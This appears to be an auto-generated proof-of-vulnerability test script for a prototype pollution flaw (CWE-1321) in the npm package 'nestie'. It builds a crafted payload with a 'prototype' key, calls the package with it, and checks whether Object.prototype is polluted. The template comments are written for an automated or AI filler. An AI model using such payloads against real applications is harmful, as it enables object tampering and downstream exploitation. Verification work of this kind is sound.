// Auto-generated PoV skeleton for disp_GHSA-m7rg-8wvq-846v (CWE-1321)
// Package: nestie
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key 'prototype'
const target = require('nestie');

// _payload is pre-built for the 'prototype' attack vector.
// direct prototype key
const _target = {};
const _payload = {"prototype": {"_dt_7785d0bc": true}};

// {{TRIGGER_CALL}}: replace this comment with the statement(s) that invoke the
// package's REAL vulnerable API so that Object.prototype['_dt_7785d0bc'] becomes true.
// Use the exact export name and FULL call signature of the vulnerable function shown
// in the patch context above. Do NOT assume a 2-argument shallow call: many merge /
// assign / unflatten utilities only reach the nested object in a recursive ("deep")
// mode, which can require an extra argument or a specific argument order/form. Match
// the function's actual signature rather than a generic (_target, _payload) guess.
// DO NOT change _payload or the if() check below.
try {
    // Trigger the prototype pollution by calling the exported function with the crafted payload.
    target(_payload, '.');
} catch (e) {}

if (({})._dt_7785d0bc === true) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}